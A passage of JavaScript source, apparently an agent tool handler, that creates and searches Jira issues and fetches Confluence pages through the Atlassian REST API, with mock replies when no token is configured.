                    'Content-Type': 'application/json',
                    Accept: 'application/json',
                },
                body: JSON.stringify({
                    fields: {
                        project: { key: args.projectKey },
                        summary: args.summary,
                        description: args.description || '',
                        issuetype: { name: args.issueType || 'Task' },
                    },
                }),
            });

            const body = await res.json();
            if (!res.ok) return `Jira API Error [${res.status}]: ${JSON.stringify(body)}`;
            return `Jira Issue Created Successfully: Key=${body.key}, ID=${body.id}, Self=${body.self}`;
        } catch (err) {
            return `Failed to execute jira_create_issue: ${err.message}`;
        }
    }

    if (name === 'jira_search_issues') {
        const domain = process.env.ATLASSIAN_DOMAIN || 'sandbox.atlassian.net';
        const email = process.env.ATLASSIAN_EMAIL || 'user@company.com';
        const token = process.env.ATLASSIAN_TOKEN || '';

        if (!token) {
            return `[JIRA REST MOCK] Searched issues with JQL '${args.jql}': 0 items found (Set ATLASSIAN_TOKEN in .env to connect live).`;
        }

        try {
            const auth = Buffer.from(`${email}:${token}`).toString('base64');
            const res = await fetch(
                `https://${domain}/rest/api/3/search?jql=${encodeURIComponent(args.jql)}`,
                {
                    headers: {
                        Authorization: `Basic ${auth}`,
                        Accept: 'application/json',
                    },
                },
            );

            const body = await res.json();
            if (!res.ok) return `Jira API Error [${res.status}]: ${JSON.stringify(body)}`;
            return JSON.stringify({
                total: body.total,
                issues: (body.issues || []).map((i) => ({
                    key: i.key,
                    summary: i.fields.summary,
                    status: i.fields.status.name,
                })),
            });
        } catch (err) {
            return `Failed to execute jira_search_issues: ${err.message}`;
        }
    }

    if (name === 'confluence_get_page') {
        const domain = process.env.ATLASSIAN_DOMAIN || 'sandbox.atlassian.net';
        const email = process.env.ATLASSIAN_EMAIL || 'user@company.com';
        const token = process.env.ATLASSIAN_TOKEN || '';

        if (!token) {
            return `[CONFLUENCE REST MOCK] Page ID '${args.pageId}' fetched (Set ATLASSIAN_TOKEN in .env to connect live).`;
        }

        try {
            const auth = Buffer.from(`${email}:${token}`).toString('base64');
            const res = await fetch(
                `https://${domain}/wiki/rest/api/content/${args.pageId}?expand=body.storage`,
                {
                    headers: {
                        Authorization: `Basic ${auth}`,
                        Accept: 'application/json',
                    },
                },
            );

            const body = await res.json();
            if (!res.ok) return `Confluence API Error [${res.status}]: ${JSON.stringify(body)}`;
            return `Confluence Page [${body.id}]: Title="${body.title}" BodySnippet="${(body.body?.storage?.value || '').substring(0, 500)}"`;
        } catch (err) {
            return `Failed to execute confluence_get_page: ${err.message}`;
        }
    }

    return `Tool not found: ${name}. Check /api/tools for the current tool registry.`;
}
